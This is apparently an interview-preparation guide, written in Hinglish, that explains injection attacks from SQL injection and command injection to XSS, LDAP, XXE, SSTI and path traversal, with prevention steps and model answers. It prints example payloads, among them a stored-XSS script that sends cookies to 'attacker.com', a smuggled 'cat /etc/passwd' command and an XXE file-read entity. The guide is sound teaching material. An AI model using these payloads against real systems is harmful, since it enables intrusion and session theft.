# 🔴 04 — INJECTIONS: Complete Interview Preparation Guide
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

## 📌 INJECTION KYA HOTA HAI?

**Injection** tab hota hai jab attacker **malicious data/code** kisi input field mein daal deta hai aur application us data ko **trusted command** ki tarah execute kar deta hai.

### Real-Life Analogy 🌍
Soch bank mein ek form hai — "Aapka naam likho." Tu likhe: `Rishu Kumar`. Bank wala padhe: OK.

Ab attacker likhe: `Rishu Kumar; DELETE ALL ACCOUNTS` — aur bank wala seedha execute kar de!

Ye injection hai — **data ki jagah code inject ho gaya**.

---

## 1️⃣ SQL INJECTION (SQLi)

### Kya Hai?
SQL database ko malicious SQL queries inject karke control karna.

### Kaise Kaam Karta Hai?

**Normal Query:**
```sql
SELECT * FROM users WHERE username='rishu' AND password='1234';
```

**Attack Input:**
```
Username: ' OR '1'='1
Password: anything
```

**Resulting Query:**
```sql
SELECT * FROM users WHERE username='' OR '1'='1' AND password='anything';
-- '1'='1' always true → ALL USERS RETURN → BYPASS!
```

### SQLi Ke Types:

#### A) In-Band SQLi (Response directly milta hai)
- **Error-Based:** Database error message mein data leak hota hai
  ```sql
  ' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()))) --
  ```
- **Union-Based:** UNION se extra data fetch karo
  ```sql
  ' UNION SELECT username, password FROM admin_users --
  ```

#### B) Blind SQLi (No direct response)
- **Boolean-Based:** True/False conditions se data guess karo
  ```sql
  ' AND 1=1 -- (page normal dikhe)
  ' AND 1=2 -- (page different dikhe → Blind SQLi confirmed!)
  ```
- **Time-Based:** Database ko sleep karwao, delay se confirm karo
  ```sql
  ' AND SLEEP(5) -- (5 second delay aaya → vulnerable!)
  ```

#### C) Out-of-Band SQLi
- DNS ya HTTP request se data bahar bhejo (advanced)

### SQLi Prevention:
1. **Prepared Statements / Parameterized Queries** ✅
   ```python
   cursor.execute("SELECT * FROM users WHERE username=?", (username,))
   ```
2. **ORM use karo** (SQLAlchemy, Hibernate)
3. **Input validation** — special characters sanitize karo
4. **WAF** (Web Application Firewall)
5. **Least privilege** — database user ko minimum permissions

---

## 2️⃣ COMMAND INJECTION (OS Injection)

### Kya Hai?
Application operating system commands execute karta hai user input ke basis pe — attacker extra commands inject kar deta hai.

### Example:
**Application:** "Enter hostname to ping"
```
Normal: ping google.com
Attack: google.com; cat /etc/passwd
```

**Server execute karta hai:**
```bash
ping google.com; cat /etc/passwd
# Pehle ping kiya, phir /etc/passwd print kar diya!
```

### Operators Used:
| Operator | Meaning | Example |
|----------|---------|---------|
| `;` | Sequence | `cmd1; cmd2` |
| `&&` | AND — dono chalenge | `cmd1 && cmd2` |
| `\|\|` | OR — ek fail toh doosra | `cmd1 \|\| cmd2` |
| `\|` | Pipe | `cmd1 \| cmd2` |
| `` `cmd` `` | Backtick — command substitution | `ls \`pwd\`` |

### Prevention:
1. **User input se OS commands execute mat karo**
2. Agar zaroor ho toh **allowlist** use karo (sirf allowed values)
3. **Subprocess with list** (Python):
   ```python
   subprocess.run(['ping', hostname])  # Safe
   subprocess.run(f'ping {hostname}', shell=True)  # DANGEROUS!
   ```

---

## 3️⃣ XSS — CROSS SITE SCRIPTING

### Kya Hai?
Attacker malicious JavaScript inject karta hai website mein — doosre users ke browser mein wo script run hoti hai.

### Types:

#### A) Stored XSS (Persistent)
- Script database mein store ho jaati hai
- Har user jo page load kare — script chalegi
- **Example:** Comment box mein script daal do:
  ```html
  <script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>
  ```
- **Impact:** Cookie theft, session hijacking

#### B) Reflected XSS (Non-Persistent)
- Script URL mein hoti hai — user click kare tabhie chalti hai
- **Example:**
  ```
  https://victim.com/search?q=<script>alert('XSS')</script>
  ```
- Phishing attacks mein use hota hai

#### C) DOM-Based XSS
- Client-side JavaScript hi vulnerable hai — server involved nahi
- DOM manipulation se hota hai
  ```javascript
  document.getElementById('name').innerHTML = location.hash;
  // URL: site.com#<img src=x onerror=alert(1)>
  ```

### XSS Prevention:
1. **Output Encoding** — `<` ko `&lt;` mein convert karo
2. **CSP (Content Security Policy)** header — sirf trusted scripts allow karo
3. **HttpOnly Cookie** — JS se cookies access nahi hogi
4. **Input Sanitization** — HTML tags strip karo

---

## 4️⃣ LDAP INJECTION

### Kya Hai?
LDAP (Lightweight Directory Access Protocol) queries mein malicious input inject karna — enterprise directory services (Active Directory) target.

### Example:
```
Normal: (&(username=rishu)(password=1234))
Attack username: *)(uid=*))(|(uid=*
Result: (&(username=*)(uid=*))(|(uid=*)(password=1234))
→ All users return!
```

### Prevention: Input validation, escape special characters `( ) * \ NUL`

---

## 5️⃣ XML INJECTION / XXE (XML External Entity)

### Kya Hai?
XML processing mein external entity reference inject karna — internal files read karo ya SSRF karo.

### Example:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<user><name>&xxe;</name></user>
```
Server `/etc/passwd` ka content return karega!

### Prevention: External entity processing disable karo.

---

## 6️⃣ HEADER INJECTION (HTTP Response Splitting)

### Kya Hai?
HTTP headers mein CRLF (`\r\n`) inject karke response split karna.

### Example:
```
Input: Location: http://site.com\r\nSet-Cookie: admin=true
→ Attacker cookies inject kar sakta hai!
```

### Prevention: CRLF characters ko headers mein strip karo.

---

## 7️⃣ TEMPLATE INJECTION (SSTI)

### Kya Hai?
Server-Side Template Injection — jab user input template engine mein directly render hota hai bina escaping ke.

### Example (Jinja2 — Python):
```
Input: {{7*7}} → Output: 49 (SSTI confirmed!)
Input: {{config.items()}} → Server config leak!
Input: {{''.__class__.__mro__[1].__subclasses__()}} → RCE possible!
```

### Prevention: User input ko template mein directly render mat karo — sanitize first.

---

## 8️⃣ PATH TRAVERSAL (Directory Traversal)

### Kya Hai?
`../` sequence use karke restricted directories access karna.

### Example:
```
Normal: /api/file?name=report.pdf
Attack: /api/file?name=../../../../etc/passwd
→ /etc/passwd read ho gaya!
```

### Prevention: Path canonicalize karo, `..` strip karo, allowlist use karo.

---

## 🛡️ INJECTION PREVENTION — MASTER CHECKLIST

| Prevention | Description |
|------------|-------------|
| **Parameterized Queries** | SQL ke liye — user input alag se bind hota hai |
| **Input Validation** | Type, length, format check karo |
| **Output Encoding** | Context-specific encoding (HTML, URL, JS) |
| **Allowlisting** | Sirf expected values allow karo |
| **Least Privilege** | Database/OS user ko minimum permissions |
| **WAF** | Web Application Firewall |
| **CSP Headers** | XSS ke liye |
| **Error Handling** | Stack trace mat dikhao |
| **Security Testing** | Regular VAPT, SAST/DAST |

---

## ❓ EXPECTED INTERVIEW QUESTIONS WITH ANSWERS

**Q1: Injection kya hota hai aur sabse common type kaunsi hai?**
> A: Injection tab hota hai jab untrusted data interpreter ko command ya query ke roop mein diya jaata hai. Sabse common SQL Injection (SQLi) hai — OWASP Top 10 mein regularly #1 ya #3 pe rehta hai.

**Q2: SQL Injection aur Blind SQL Injection mein kya fark hai?**
> A: Normal SQLi mein error ya data directly response mein dikhta hai. Blind SQLi mein koi direct output nahi — Boolean conditions (true/false response) ya time delays (SLEEP) se data infer karte hain.

**Q3: XSS ke teen types kya hain aur sabse dangerous kaunsa?**
> A: Stored, Reflected, DOM-based. Stored XSS sabse dangerous hai kyunki wo database mein store hoti hai aur har visitor pe attack hota hai bina kisi special link click ke.

**Q4: SQLi se kaise bacha jaa sakta hai?**
> A: Parameterized queries/prepared statements use karo (most effective), ORMs use karo, input validation karo, WAF deploy karo, least privilege principle follow karo database users ke liye.

**Q5: Command Injection aur SQL Injection mein kya fark hai?**
> A: SQLi database queries target karta hai. Command Injection OS commands target karta hai. SQLi se data leak/manipulate hota hai. Command Injection se full system compromise ho sakta hai — RCE (Remote Code Execution).

**Q6: OWASP Top 10 mein Injection kitne number pe hai?**
> A: OWASP 2021 Top 10 mein A03 pe hai — "Injection" category mein SQLi, NoSQLi, OS Command Injection, LDAP Injection, XXE sab aate hain.

**Q7: Apne internship/CTF experience mein kaunsi injection vulnerability mili?**
> A: (Resume se) "Network Security Internship mein 50+ endpoints assess karte time web application mein SQLi vulnerability identify ki. CTF competitions mein SQLi, XSS, aur Path Traversal challenges solve kiye hain."

---
*File 4 of 10 — Injections Complete ✅*
